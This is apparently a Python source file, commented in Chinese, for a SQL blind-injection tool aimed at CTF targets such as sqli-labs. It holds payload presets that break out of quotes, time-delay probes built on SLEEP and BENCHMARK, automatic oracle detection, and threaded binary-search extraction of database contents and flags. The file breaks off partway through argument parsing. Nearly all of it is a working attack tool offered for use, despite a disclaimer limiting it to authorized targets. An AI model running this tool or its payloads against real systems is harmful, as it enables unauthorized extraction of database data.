#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
bool_blind.py -- 稳定 & 快速的 SQL 布尔盲注脚本（CTF / 授权测试用）

核心设计
  * 自动探测目标长度：先 length(...)>0 确认存在，再指数扩张找上界，最后二分收敛
    （37 字符的 flag 只需约 17 次请求就能拿到准确长度）
  * 每个字符二分查找 ASCII（0~127，约 7 次请求/字符），可选多线程并行
  * 稳定性：
      - 同一条件用 TRUE / FALSE 两种 payload 各问一次（天然两票），
        两票打架时自动补第三票定胜负（防"偶尔回错一次"的靶场）
      - 网络异常指数退避重试（--retries），429/5xx 自动重试
      - 抽取失败的位置先并行跑、再串行补抽，最后仍失败会用 ? 明确标出（不静默错位）
      - 请求限流（--delay）、全局超时（--max-time）、实时进度与 req/s
      - 启动时用恒真/恒假探针自检，判定方式不可靠会明确报警
  * 自动识别判定方式：--match 正则 > HTTP 状态码 > 响应特征串 > 响应长度 > 相似度
  * 注入点：URL 里用 * 标记（最省心），或按 GET/POST/Cookie/Header 参数名注入
  * 只依赖 requests；没装则自动回退标准库

快速上手
  1) 自检（强烈建议先跑，确认 TRUE/FALSE 判定可靠）
       python bool_blind.py --url "http://T/Less-8/?id=*" --preset gt-id --probe
  2) 读数据库名
       python bool_blind.py --url "http://T/Less-8/?id=*" --preset gt-id \
           --expr "ascii(substr(database(),{i},1))>{c}"
  3) 读 flag（默认查 select group_concat(flag) from flag）
       python bool_blind.py --url "http://T/Less-8/?id=*" --preset gt-id
  4) 不知道表名/列名时
       python bool_blind.py --url "http://T/Less-8/?id=*" --preset gt-id --list-tables

⚠️ 用法要点（* 标记的语义）
  * 处的内容会被 payload **整体替换**。所以：
    写 id=*   + --preset int      -> 最终是 id=1 AND (...)          ✅
    写 id=1*  + --preset int      -> 最终是 id=11 AND (...)         ❌ 多了一个 1
    写 id=1*  + --preset plain    -> 最终是 id=1 AND (...)          ✅
  引号型题目（--preset gt-id）通常写 id=* 或 id=1*，两种都可以。

payload 自定义
  --true-payload "1' AND ({q})-- -"      TRUE  分支，{q} 是条件表达式
  --false-payload "1' AND NOT ({q})-- -" FALSE 分支
  --probe-true / --probe-false           恒真/恒假探针（探测页面真假特征用）
  条件表达式里 {i} 为字符位置、{c} 为比较阈值，例如：
    --expr "ascii(substr((select group_concat(flag) from flag),{i},1))>{c}"

自测（不需要真实靶场）
    python mock_target.py 8899        # 另开一个窗口起本地靶场
    python test_bool_blind.py         # 一键回归，30 项检查

免责声明：仅在你拥有授权的靶场/测试环境使用。
"""

import argparse
import os
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor

try:
    import requests
except ImportError:
    requests = None

if sys.version_info[0] < 3 or (sys.version_info[0] == 3 and sys.version_info[1] < 6):
    sys.exit("[!] 需要 Python 3.6+")

# --------------------------------------------------------------------------- #
# payload 预设：{q} = 条件表达式
# --------------------------------------------------------------------------- #
PRESETS = {
    "gt-id":     ("1' AND ({q})-- -",  "1' AND NOT ({q})-- -"),
    "gt-id-h":   ("1' AND ({q})#",     "1' AND NOT ({q})#"),
    "double-q":  ("1\" AND ({q})-- -", "1\" AND NOT ({q})-- -"),
    "int":       ("1 AND ({q})",       "1 AND NOT ({q})"),
    "paren":     ("1) AND ({q})-- -",  "1) AND NOT ({q})-- -"),
    "dbl-paren": ("1)) AND ({q})-- -", "1)) AND NOT ({q})-- -"),
    "plain":     ("{q}",               "NOT ({q})"),
}

# 每个预设对应的"恒真 / 恒假"探针 payload：
# 只用于启动时探测页面的真假响应特征，和上面的抽取模板完全独立，
# 这样即使模板里没有 * 标记（例如 int / plain），探针也能正常工作。
PROBE_HINTS = {
    "gt-id":     ("1' AND (1=1)-- -",  "1' AND (1=2)-- -"),
    "gt-id-h":   ("1' AND (1=1)#",     "1' AND (1=2)#"),
    "double-q":  ("1\" AND (1=1)-- -", "1\" AND (1=2)-- -"),
    "int":       ("1 AND (1=1)",       "1 AND (1=2)"),
    "paren":     ("1) AND (1=1)-- -",  "1) AND (1=2)-- -"),
    "dbl-paren": ("1)) AND (1=1)-- -", "1)) AND (1=2)-- -"),
    "plain":     ("1=1",               "1=2"),
}

FLAG_RE = re.compile(r"[A-Za-z0-9_]{0,12}\{[^{}\s]{1,200}\}")
PRINT_LOCK = threading.Lock()
_SPLICE_WARN = []          # 拼 URL 时发现的可疑点（只提示一次）


def log(msg=""):
    with PRINT_LOCK:
        sys.stdout.write(str(msg) + "\n")
        sys.stdout.flush()


def majority(votes):
    """多数票（注意括号：* 的优先级高于 >）。"""
    if not votes:
        return False
    return (sum(1 for v in votes if v) * 2) > len(votes)


def setup_console():
    """让中文在 Windows 控制台 / 重定向管道里都不乱码。"""
    try:
        if hasattr(sys.stdout, "reconfigure"):
            sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:  # noqa: BLE001
        pass
    if os.name == "nt":
        try:
            import ctypes
            ctypes.windll.kernel32.SetConsoleOutputCP(65001)
        except Exception:  # noqa: BLE001
            pass


class Stopwatch(object):
    """全局计时 + 超时判定。"""

    def __init__(self, limit=0):
        self.t0 = time.time()
        self.limit = float(limit or 0)

    @property
    def elapsed(self):
        return time.time() - self.t0

    def expired(self):
        return bool(self.limit) and self.elapsed > self.limit


# --------------------------------------------------------------------------- #
# HTTP 引擎：限速 + 重试 + 计数
# --------------------------------------------------------------------------- #
class RequestEngine(object):
    def __init__(self, args):
        self.args = args
        os.environ.setdefault("NO_PROXY", "*")  # 防止系统代理干扰本地靶场
        self.sess = None
        if requests is not None:
            self.sess = requests.Session()
            self.sess.trust_env = not args.ignore_env_proxy
            if args.proxy:
                self.sess.proxies = {"http": args.proxy, "https": args.proxy}
        self.lock = threading.Lock()
        self.count = 0
        self.errors = 0
        self.retries_used = 0
        self.slow = 0
        self._pace_lock = threading.Lock()
        self._next_slot = 0.0

    # ---- 限速 ----
    def _pace(self):
        if self.args.delay <= 0:
            return
        with self._pace_lock:
            now = time.time()
            wait = self._next_slot - now
            self._next_slot = max(now, self._next_slot) + self.args.delay
        if wait > 0:
            time.sleep(wait)

    # ---- 单次底层请求 ----
    def _once(self, url, data, headers, cookies):
        if self.sess is not None:
            if self.args.method.upper() == "POST":
                r = self.sess.post(url, data=data, headers=headers, cookies=cookies,
                                   timeout=self.args.timeout,
                                   allow_redirects=not self.args.no_redirect)
            else:
                r = self.sess.get(url, headers=headers, cookies=cookies,
                                  timeout=self.args.timeout,
                                  allow_redirects=not self.args.no_redirect)
            return r.status_code, r.text
        import urllib.request
        import urllib.parse
        import urllib.error
        body = urllib.parse.urlencode(data).encode() if data else None
        req = urllib.request.Request(url, data=body, headers=headers or {})
        try:
            r = urllib.request.urlopen(req, timeout=self.args.timeout)
            return r.getcode(), r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as e:
            return e.code, e.read().decode("utf-8", "replace")

    # ---- 带重试的请求（返回 (状态码, 文本, 耗时秒)）----
    def fetch(self, payload):
        url, data, headers, cookies = self.build_request(payload)
        last = None
        for attempt in range(self.args.retries + 1):
            try:
                self._pace()
                t = time.time()
                status, text = self._once(url, data, headers, cookies)
                dt = time.time() - t
                with self.lock:
                    self.count += 1
                    if dt > self.args.slow:
                        self.slow += 1
                if status == 429 or status in (500, 502, 503, 504):
                    raise RuntimeError("HTTP %d" % status)
                return status, text, dt
            except Exception as e:  # 网络错误 / 被限流 统一重试
                last = e
                with self.lock:
                    self.errors += 1
                    if attempt > 0:
                        self.retries_used += 1
                if attempt < self.args.retries:
                    time.sleep(min(self.args.retry_backoff * (2 ** attempt), 8.0))
        raise RuntimeError("请求连续失败（重试 %d 次）: %s" % (self.args.retries, last))

    # ---- 构造请求：URL 里的 * 优先 ----
    def build_request(self, payload):
        a = self.args
        headers = dict(a.headers)
        cookies = dict(a.cookies)

        if a.method.upper() == "POST":
            data = dict(a.post_data)
            if a.inject == "post" or a.inject == "replace_pattern":
                data[a.param] = payload
            else:
                data[a.param] = data.get(a.param, "") + payload
            return a.url, data, headers, cookies

        if a.url.count("*") == 1:
            # ⚠️ 必须把 payload 里的 # 编码成 %23。
            # requests 只在用 params= 时才自动编码；直接拼进 URL 的裸 # 会被当成
            # fragment 丢掉，于是 "# 注释" 型 payload（登录框最常见）被截断成半截
            # 语句，症状就是"恒真和恒假响应完全一样、自检不稳定、抽出 \x7f"。
            return self._splice(a.url, payload), None, headers, cookies
        if a.inject == "cookie":
            cookies[a.param] = payload
            return a.url, None, headers, cookies
        if a.inject == "header":
            headers[a.param] = payload
            return a.url, None, headers, cookies

        from urllib.parse import urlencode, urlsplit, parse_qsl, urlunsplit
        parts = urlsplit(a.url)
        items = parse_qsl(parts.query, keep_blank_values=True)
        out, hit = [], False
        for k, v in items:
            if k == a.param:
                hit = True
                out.append((k, v + payload if a.inject == "append" else payload))
            else:
                out.append((k, v))
        if not hit:
            out.append((a.param, payload))
        new_url = urlunsplit((parts.scheme, parts.netloc, parts.path,
                              urlencode(out), parts.fragment))
        return new_url, None, headers, cookies

    @staticmethod
    def _splice(url_with_star, payload):
        """把 payload 填进 URL 的 * 处，并保证 # 之类的字符被正确编码。

        保留 SQL 里常用的符号不做编码，只编码会破坏 URL 结构的字符（#、&、+、%）。

        ⚠️ 顺手修一个最容易踩的坑：`?id=1*` + 模板 `1' AND ({q})-- -`
        会拼成 `id=11' AND ...`，条件恒假，症状是"抽出来全问号/全是 \\x7f"。
        这里检测到前缀重复就自动去掉，并提示改用 `*`。
        """
        from urllib.parse import quote
        safe = quote(payload, safe="'\"()=-_.,<>!;:/@*[]{}|~")
        head, _, tail = url_with_star.partition("*")
        # 防"前缀重复"：?id=1* + payload "1' AND ..." 会拼成 id=11' AND ...
        # （条件恒假，症状是抽出来全问号）。检测到就去掉 URL 里那个重复值。
        m = re.match(r"^([0-9A-Za-z_]+)", payload)
        if m:
            val = m.group(1)
            if head.endswith("=" + val):
                head = head[: -len(val)]
                _SPLICE_WARN.append(
                    "检测到 * 前面已有 %r，payload 又以 %r 开头，会拼成 %s%s（条件恒假）。"
                    "已自动去掉重复值；建议 URL 直接写 ?id=*" % (val, val, val, val))
        return head + safe + tail


# --------------------------------------------------------------------------- #
# 判定器：把响应映射成 True / False
# --------------------------------------------------------------------------- #
class Oracle(object):
    """把 HTTP 响应翻译成 True / False。

    判定方式按可靠性从高到低自动选择：
      1. regex      用户用 --match 指定（最可靠）
      2. status     TRUE / FALSE 的 HTTP 状态码不同
      3. contains   自动从两次响应的差异里学到"特征串"，
                    要求 TRUE 响应含它 / FALSE 响应不含它
      4. length     两次响应长度不同
      5. time       上面全一样，但 TRUE 明显更慢（时间盲注）
      6. similarity 兜底：比谁更像 TRUE 响应（最不靠谱，会告警）
    """

    def __init__(self, engine, args):
        self.e = engine
        self.a = args
        t, f = make_time_probes(args)
        ts, tt, tsec = engine.fetch(args.probe_true)
        fs, ft, fsec = engine.fetch(args.probe_false)

        # 内容型探针看不出来时，用"成立就睡 / 不成立就不睡"的延时探针测真实时间差。
        # 各种目标能接受的延时写法不同（裸 IF 在很多题上不睡），所以自动挑一种真的睡的。
        self.tp_t, self.tp_f = t, f
        self.time_shape = ""
        timed = False
        if ts == fs and tt == ft:
            pick_t, pick_f, shape = pick_time_probe(engine, args)
            if pick_t:
                self.tp_t, self.tp_f = pick_t, pick_f
                self.time_shape = shape
                _, _, t_sec = engine.fetch(pick_t)
                _, _, f_sec = engine.fetch(pick_f)
                timed = (t_sec >= args.time_threshold
                         and f_sec <= args.time_threshold
                         and (t_sec - f_sec) >= args.time_threshold)
                if timed or args.time_blind:
                    # 时间盲注（或用户强制）：以延时探针的数据为基准
                    ts, tt, tsec = ts, tt, t_sec
                    fs, ft, fsec = fs, ft, f_sec

        self.t_status, self.t_text, self.t_time = ts, tt, tsec
        self.f_status, self.f_text, self.f_time = fs, ft, fsec
        self.marker = None
        self.want_present = True
        self.time_test = None          # (恒真耗时, 恒假耗时)，仅时间模式用
        self.detected = ""             # 自动识别过程说明

        if args.match:
            self.mode = "regex"
            self.marker = args.match
        elif self.t_status != self.f_status:
            self.mode = "status"
            self.marker = self.t_status
        else:
            found = None if timed else self._learn_marker(self.t_text, self.f_text)
            if found:
                self.mode = "contains"
                self.marker, self.want_present = found
            elif (not timed) and len(self.t_text) != len(self.f_text):
                self.mode = "length"
                self.marker = max(len(self.t_text), len(self.f_text))
            elif timed:
                self.mode = "time"
                self.marker = args.time_threshold
                self.time_test = (self.t_time, self.f_time)
                self.detected = ("恒真 %.2fs vs 恒假 %.2fs（阈值 %.2fs）%s"
                                 % (self.t_time, self.f_time, args.time_threshold,
                                    ("  延时写法: " + self.time_shape) if self.time_shape else ""))
            else:
                self.mode = "similarity"
        if args.time_blind and self.mode != "time":
            self.mode = "time"
            self.marker = args.time_threshold
            self.time_test = (self.t_time, self.f_time)
            self.detected = "由 --time-blind 强制启用"
        # 用学到的判定方式核对"恒真 / 恒假"探针，顺便确认方向没反
        self.probe_sane = (self.is_true((self.t_status, self.t_text, self.t_time))
                           and not self.is_true((self.f_status, self.f_text, self.f_time)))

    def _looks_timed(self):
        """内容/长度都一样时，看是不是"恒真明显更慢"（时间盲注）。"""
        gap = self.t_time - self.f_time
        return (gap >= self.a.time_threshold
                and self.f_time <= self.a.time_threshold)

    @staticmethod
    def _learn_marker(t, f):
        """找出 TRUE 响应独有的片段（或 FALSE 响应独有的片段）。

        要点：先把两边两端相同的部分剥掉，剥的时候受"较短那串"限制 ——
        否则差异区间的切片会伸进相同的尾部（HTML 模板），
        学到个两边都有的垃圾特征，判定就废了。
        """
        n = min(len(t), len(f))
        p = 0
        while p < n and t[p] == f[p]:
            p += 1
        # 尾部相同部分最多只能到 n - p（即差异区间不重叠）
        q = 0
        while q < (n - p) and t[len(t) - 1 - q] == f[len(f) - 1 - q]:
            q += 1
        t_mid = t[p:len(t) - q]
        f_mid = f[p:len(f) - q]
        for frag, present in ((t_mid, True), (f_mid, False)):
            frag = frag.strip()
            if not frag:
                continue
            # 特征串必须"一边有一边没有"才可靠
            if (frag in t) != (frag in f) and len(frag) >= 2:
                return frag, present
            # 整段差异太长（含大量上下文）时，退一步找更短的标志性片段
            for piece in re.split(r"[\s<>\"'=;:/]+", frag):
                if len(piece) >= 3 and (piece in t) != (piece in f):
                    return piece, present
        return None

    def describe(self):
        if self.mode == "regex":
            return "正则匹配 %r（--match 指定）" % self.marker
        if self.mode == "status":
            return "HTTP 状态码 == %d" % self.marker
        if self.mode == "contains":
            return ("响应%s特征串 %r" % ("包含" if self.want_present else "不含", self.marker))
        if self.mode == "length":
            return "响应长度 >= %d（TRUE %d 字节 / FALSE %d 字节）" % (
                self.marker, len(self.t_text), len(self.f_text))
        if self.mode == "time":
            return "响应耗时（时间盲注：慢 >= %.2fs 判为真）%s" % (
                self.marker, ("  " + self.detected) if self.detected else "")
        return "响应相似度比较（不可靠！建议加 --match）"

    def is_true(self, resp):
        status, text = resp[:2]
        elapsed = resp[2] if len(resp) > 2 else 0.0
        if self.mode == "regex":
            return re.search(self.marker, text, re.S) is not None
        if self.mode == "status":
            return status == self.marker
        if self.mode == "contains":
            return (self.marker in text) is self.want_present
        if self.mode == "length":
            return len(text) >= self.marker
        if self.mode == "time":
            return elapsed >= self.marker
        return self._sim(text) >= max(self._sim(self.t_text, self.f_text), 1)

    def _sim(self, text, other=None):
        """与参考文本的最长公共前缀长度（模拟页面差异度）。"""
        if other is None:
            return self._sim(text, self.t_text)

        def common(x, y):
            if x == y:
                return 10 ** 6
            n = min(len(x), len(y))
            i = 0
            while i < n and x[i] == y[i]:
                i += 1
            return i
        return common(text, other)

    # ---- 指纹自检：用恒真/恒假探针复验判定方向 ----
    def self_check(self, rounds=2):
        if self.mode == "time":
            return self._self_check_time(rounds)
        bad = 0
        for _ in range(rounds):
            if not self.is_true(self.e.fetch(self.a.probe_true)):
                bad += 1
            if self.is_true(self.e.fetch(self.a.probe_false)):
                bad += 1
        return bad

    def _self_check_time(self, rounds=2):
        """时间盲注的自检：延时探针必须"稳定地慢"，不睡的那支必须"稳定地快"。"""
        if not (self.tp_t and self.tp_f):
            self.tp_t, self.tp_f = make_time_probes(self.a)
        bad = 0
        for _ in range(rounds):
            slow = self.e.fetch(self.tp_t)[2]
            fast = self.e.fetch(self.tp_f)[2]
            if slow < self.marker:
                bad += 1
            if fast >= self.marker:
                bad += 1
        return bad


# --------------------------------------------------------------------------- #
# 单条件判定（带缓存 + 抗抖动的 2/3 票机制）
# 说明：同一条件用 TRUE/FALSE 两种 payload 各问一次，天然就是两票。
#      两票一致直接采信；不一致再补第三票（重发 TRUE payload）定胜负。
# --------------------------------------------------------------------------- #
class Condition(object):
    def __init__(self, extractor, key, expr):
        self.ex = extractor
        self.key = key
        self.expr = expr

    def ask(self, stop=None):
        ex = self.ex
        with ex.cache_lock:
            hit = ex.cache.get(self.key)
        if hit is not None:
            return hit

        t_tpl, f_tpl = ex.a.true_payload, ex.a.false_payload
        if ex.o.mode == "time":
            # ⚠️ 时间盲注必须用"延时支"：条件成立就 sleep，看耗时判真假。
            # 用原始的 --true-payload 会秒回（那里面没有 sleep）。
            t_tpl = _time_query(ex.a, "({q})")
            f_tpl = _time_query(ex.a, "NOT ({q})")
        votes = [
            ex.o.is_true(ex.e.fetch(t_tpl.format(q=self.expr))),
            not ex.o.is_true(ex.e.fetch(f_tpl.format(q=self.expr))),
        ]
        if votes[0] != votes[1]:          # 两票打架 -> 第三票（重发 TRUE）定胜负
            votes.append(ex.o.is_true(ex.e.fetch(t_tpl.format(q=self.expr))))
        val = majority(votes)

        with ex.cache_lock:
            ex.cache[self.key] = val
        return val


# --------------------------------------------------------------------------- #
# 抽取器
# --------------------------------------------------------------------------- #
class Extractor(object):
    def __init__(self, args, engine, oracle):
        self.a = args
        self.e = engine
        self.o = oracle
        self.cache = {}
        self.cache_lock = threading.Lock()
        self.t0 = time.time()

    # ---- 构造条件对象 ----
    def condition(self, tmpl, **kw):
        """tmpl 里可用 {i} {c} 以及 render 时传入的关键字。"""
        expr = tmpl.format(**kw)
        key = tuple(sorted((k, v) for k, v in kw.items()))
        return Condition(self, key, expr)

    # ---- 通用二分 ----
    def binary_boundary(self, make_cond, lo, hi, stop):
        """在 cond(c) ≙ "value > c" 且 cond(lo) 为真、cond(hi) 为假时，返回 value-1。

        ⚠️ 必须 +1 才是真正的值：谓词是严格大于，二分收敛到的是"最后一个满足
        >c 的 c"，也就是 value-1。这里返回边界 c，由调用方换算。
        """
        while hi - lo > 1:
            if stop.expired():
                raise RuntimeError("全局超时（--max-time，已用 %.0fs）" % stop.elapsed)
            mid = (lo + hi) // 2
            if make_cond(mid).ask(stop):
                lo = mid
            else:
                hi = mid
        return lo

    # ---- 探测 length(TARGET) ----
    def get_length(self, len_expr, stop):
        """返回 length(...) 的精确值（先指数找上界，再二分收敛）。"""
        tmpl = "({0})>{{c}}".format(len_expr)
        make = lambda c: self.condition(tmpl, c=c)
        if not make(0).ask(stop):
            return 0
        hi, lo = 1, 0
        while hi < self.a.max_len:
            if stop.expired():
                raise RuntimeError("全局超时（--max-time，已用 %.0fs）" % stop.elapsed)
            if not make(hi).ask(stop):
                break
            lo, hi = hi, hi * 2
        hi = min(hi, self.a.max_len)
        if make(hi).ask(stop):          # 到达上限仍为真 -> 按下限报
            return hi
        return self.binary_boundary(make, lo, hi, stop) + 1

    # ---- 主流程 ----
    def run(self, stop):
        a = self.a
        len_expr = a.len_expr or self.derive_length_expr(a.expr)
        limit = a.max_chars
        if len_expr and not a.skip_length:
            n = self.get_length(len_expr, stop)
            log("[+] 自动探测长度: %d   [%s]" % (n, len_expr))
            if n <= 0:
                log("[!] 长度为 0：目标字段为空，或 payload / 判定方式有误")
                return ""
            limit = min(n, a.max_chars)
            if n > a.max_chars:
                log("[!] 长度 %d 超过 --max-chars=%d，只抽前 %d 个字符"
                    % (n, a.max_chars, a.max_chars))
            # 长度自检：第 n 位应有字符、第 n+1 位应为空。
            # 注意条件缓存：i=n 的那次查询在抽取阶段会复用，不额外花请求。
            tail_ok = self.condition(a.expr, **{"i": n, "c": 0}).ask(stop)
            over = self.condition(a.expr, **{"i": n + 1, "c": 0}).ask(stop)
            if not tail_ok or over:
                log("[!] 长度自检异常（第 %d 位有字符=%s，第 %d 位有字符=%s）。"
                    "length() 可能解析错了对象，建议用 --len-expr 手动指定"
                    % (n, tail_ok, n + 1, over))
        elif a.skip_length:
            log("[*] 跳过长度探测，抽取前 %d 个字符" % limit)
        else:
            log("[!] 无法推导 length()，回退为抽到 NULL 为止（最多 %d 字符）" % limit)

        text, missing = self.extract(1, limit, stop)
        if not missing and len(text) < limit:
            log("[!] 只取到 %d/%d 个字符（遇到 NULL 提前结束）" % (len(text), limit))
        return text

    def extract(self, start, end, stop):
        """抽 [start, end] 区间的字符；返回 (文本, 失败位置列表)。

        失败位置不会静默丢弃：先在线程池里跑一遍，再对失败位置串行重试，
        最后仍失败的会明确报出来（避免结果悄悄错位）。
        """
        a = self.a
        res = {}

        if a.threads <= 1:
            for i in range(start, end + 1):
                try:
                    res[i] = self.char_at(i, stop)
                except Exception as e:  # noqa: BLE001
                    res[i] = "ERR"
                    log("[!] 位置 %d 抽取失败: %s" % (i, e))
                if not a.quiet and (i % 8 == 0 or i == end):
                    log("    ... %d/%d  (%.1fs, %d req)"
                        % (i, end, time.time() - self.t0, self.e.count))
        else:
            def work(i):
                try:
                    res[i] = self.char_at(i, stop)
                except Exception:  # noqa: BLE001
                    res[i] = "ERR"

            with ThreadPoolExecutor(max_workers=a.threads) as pool:
                list(pool.map(work, range(start, end + 1)))

            failed = [i for i in range(start, end + 1) if res.get(i) == "ERR"]
            if failed:
                log("[!] %d 个位置首次失败，正在串行重试..." % len(failed))
                for i in failed:
                    try:
                        res[i] = self.char_at(i, stop)
                    except Exception as e:  # noqa: BLE001
                        log("[!] 位置 %d 重试仍失败: %s" % (i, e))

        text, missing = [], []
        for i in range(start, end + 1):
            v = res.get(i)
            if isinstance(v, int):
                text.append(chr(v))
            else:
                missing.append(i)
                text.append("?")
        if missing:
            log("[!] 以下位置未能取到字符（结果中用 ? 占位）: %s" % missing)
        return "".join(text), missing

    def char_at(self, i, stop):
        """返回第 i 个字符的 ASCII；位置越界 / NULL 返回 None。"""
        if not self.condition(self.a.expr, **{"i": i, "c": 0}).ask(stop):
            return None
        boundary = self.binary_boundary(
            lambda c: self.condition(self.a.expr, **{"i": i, "c": c}), 0, 127, stop)
        return boundary + 1

    @staticmethod
    def derive_length_expr(expr):
        """从 '...substr(<TARGET>,{i},1)...' 里提取 length(<TARGET>)。

        要点：
          * substr 的目标常含括号（子查询），必须做括号配对，不能用非贪婪正则；
          * 配对结束后剥掉形如 ",{i},1" 的参数列表，剩下的才是 TARGET。
        """
        m = re.search(r"\bsubstr\s*\(", expr, re.I)
        if not m:
            return None
        start = m.end()                 # TARGET 的起点（substr 的左括号之后）
        depth, i = 1, start
        while i < len(expr):
            ch = expr[i]
            if ch == "(":
                depth += 1
            elif ch == ")":
                depth -= 1
                if depth == 0:
                    break
            i += 1
        if depth != 0:
            return None
        target = expr[start:i]          # 形如 "(select flag from flag),{i},1"
        target = re.split(r",\s*\{i\}\s*,", target)[0].strip()
        if not target:
            return None
        return "length(%s)" % target


# --------------------------------------------------------------------------- #
# 时间盲注：延时探针
# --------------------------------------------------------------------------- #
def make_time_probes(args):
    """生成一对延时探针 payload（默认形状）。

      `... AND (SELECT 1 FROM (SELECT IF(({q}),SLEEP(n),0))x)-- -`      条件成立 -> 睡
      `... AND (SELECT 1 FROM (SELECT IF(({q}),0,SLEEP(n)))x)-- -`      条件不成立 -> 睡
    """
    return (_time_query(args, "(1=1)"), _time_query(args, "(1=2)"))


# 各种目标能接受的"延时子句"写法，按常用度排序。
# 有的环境裸 SLEEP 在顶层不执行、有的 IF 被过滤，所以逐个试，哪个真睡用哪个。
TIME_PROBE_CANDIDATES = [
    ("子查询 IF", "SELECT 1 FROM (SELECT IF(({q}),SLEEP({s}),0))x"),
    ("子查询 CASE", "SELECT 1 FROM (SELECT CASE WHEN {q} THEN SLEEP({s}) ELSE 0 END)x"),
    ("裸 SLEEP 条件", "SELECT 1 FROM (SELECT SLEEP({s}))x AND ({q})"),
    ("裸 IF 顶层", "IF(({q}),SLEEP({s}),0)"),
    ("BENCHMARK", "IF(({q}),BENCHMARK(20000000,MD5(1)),0)"),
]


def _time_query(args, cond):
    """把条件放进"成立就睡"的表达式。

    ⚠️ 踩过的坑：
      1. 裸 `IF(...)`/`SLEEP()` 放顶层，在 sqli-labs / MySQL 上**根本不睡**，
         必须包进 `SELECT ... FROM (...)` 子查询。
      2. 括号必须配平：`IF((cond),SLEEP(n),0)` —— 别忘了给 IF 收尾。
    默认形状： `AND (SELECT 1 FROM (SELECT IF(({q}),SLEEP({s}),0))x)-- -`
    --time-probe 可以给"完整子句"（含 {q}），也可以只给延时函数（如 SLEEP({s})）。
    """
    tpl = getattr(args, "time_probe", None) or "SELECT 1 FROM (SELECT IF(({q}),SLEEP({s}),0))x"
    if "{q}" not in tpl:
        # 只给了延时函数（如 SLEEP({s})）：自己补齐成完整子句
        if "{s}" not in tpl:
            tpl = tpl + " SLEEP({s})"
        tpl = "SELECT 1 FROM (SELECT IF(({q}),%s,0))x" % tpl
    elif "{s}" not in tpl and "sleep" not in tpl.lower() and "benchmark" not in tpl.lower():
        # 有 {q} 但既没有 {s} 也没有任何延时函数：补一个 SLEEP
        tpl = tpl + " SLEEP({s})"
    seconds = getattr(args, "sleep_seconds", None)
    if not seconds:
        seconds = round(max(getattr(args, "time_threshold", None) or 1.0, 0.3) * 2, 2)
    inner = tpl.format(q=cond, s=seconds)
    outer = args.true_payload
    if "{q}" not in outer or outer.strip() == "{q}":
        # 1) 传进来的不是模板（旧版结论里的成品 payload），或
        # 2) 模板是 "{q}"（诊断工具内部用的 plain 预设，没有任何闭合/注释外壳）
        # 这两种情况都得用真正的注入骨架，否则 payload 不成立、根本不睡。
        outer = getattr(args, "preset_hint", None) or (
            PRESETS["gt-id"][0] if "'" in outer else PRESETS["int"][0])
        if outer == "gt-id":
            outer = PRESETS["gt-id"][0]
        elif outer == "int":
            outer = PRESETS["int"][0]
    return outer.format(q=inner)


def pick_time_probe(engine, args, verbose=False):
    """挨个试 TIME_PROBE_CANDIDATES，返回"真的会睡"的那一对探针。

    返回 (真探针, 假探针, 说明)。都不可用时返回 (None, None, 说明)。
    """
    for name, tpl in TIME_PROBE_CANDIDATES:
        probe_args = _TimeArgs(args, tpl, getattr(args, "preset_hint", None))
        try:
            t, f = make_time_probes(probe_args)
            _, _, t_sec = engine.fetch(t)
            _, _, f_sec = engine.fetch(f)
        except Exception:  # noqa: BLE001
            continue
        ok = (t_sec >= args.time_threshold
              and f_sec <= args.time_threshold
              and (t_sec - f_sec) >= args.time_threshold)
        if verbose:
            log("[i] 延时探针【%s】真 %.2fs / 假 %.2fs %s"
                % (name, t_sec, f_sec, "可用 ✓" if ok else "不行"))
        if ok:
            return t, f, ("%s（真 %.2fs / 假 %.2fs）" % (name, t_sec, f_sec))
    return None, None, "试遍所有延时写法都没睡"


class _TimeArgs(object):
    """把一个新的延时子句套到已有参数上（不改动原对象）。

    注意要显式带上 preset_hint —— 它是"该用哪个注入骨架"的提示，
    调用方会在构造本对象之后才设到 base 上，浅拷贝会漏掉。
    """

    def __init__(self, base, time_probe, preset_hint=None):
        self.__dict__.update(vars(base))
        self.time_probe = time_probe
        if preset_hint:
            self.preset_hint = preset_hint


# --------------------------------------------------------------------------- #
# 取码函数识别：MySQL 用 ascii()，SQLite 用 unicode()
# --------------------------------------------------------------------------- #
ASCII_CANDIDATES = ["ascii", "unicode"]


def pick_ascii_func(engine, args, oracle, verbose=False):
    """找出这个目标支持哪个"取 ASCII 码"的函数。

    SQLite 没有 ascii()，用它会直接报错 —— 表现就是"长度测得出、但每个位置
    都取不到字符"。这里用一对必然成立/不成立的比较来识别：
      正确函数: (func(substr(...))>0)    -> 真
      错误函数: 语句报错                  -> 既不是真也不是假
    """
    tmpl = args.expr
    if "ascii(substr" not in tmpl:
        return None, "表达式里没有 ascii(substr，保持不变"
    for func in ASCII_CANDIDATES:
        probe_expr = tmpl.replace("ascii(substr", "%s(substr" % func, 1)
        probe_args = _TimeArgs(args, None)
        probe_args.expr = probe_expr
        ex = Extractor(probe_args, engine, oracle)
        try:
            exists = ex.condition(probe_expr, **{"i": 1, "c": 0}).ask(None)
        except Exception:  # noqa: BLE001
            continue
        # 再问一个必然为假的，确认这个函数的结果真的能区分真假
        try:
            false_side = ex.condition(probe_expr, **{"i": 1, "c": 255}).ask(None)
        except Exception:  # noqa: BLE001
            false_side = None
        if verbose:
            log("[i] 取码函数 %-8s: 存在=%s 上限=%s" % (func, exists, false_side))
        if exists and false_side is False:
            return func, "可用"
    return None, "两个候选都没通过"


# --------------------------------------------------------------------------- #
# 参数解析
# --------------------------------------------------------------------------- #
def parse_args(argv=None):
    p = argparse.ArgumentParser(
        description="SQL 布尔盲注：自动探测长度 + 二分抽取 + 并发加速 + 抗抖动",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog='示例: python bool_blind.py --url "http://T/Less-8/?id=1*" --preset gt-id --probe')

    p.add_argument("--url", required=True, help="目标 URL；用 * 标记注入点（最省事）")
    p.add_argument("--method", default="GET", type=str.upper, choices=["GET", "POST"])
    p.add_argument("--param", default="id", help="参数名（按参数注入时使用，默认 id）")
    p.add_argument("--inject", default="replace",
                   choices=["replace", "append", "cookie", "header"],
                   help="注入位置：replace 覆盖参数值 / append 追加 / cookie / header")
    p.add_argument("--post-data", default="", help="POST 的其他字段，如 user=a&pass=b")
    p.add_argument("--preset", default="gt-id", choices=sorted(PRESETS),
                   help="payload 预设（默认 gt-id）")
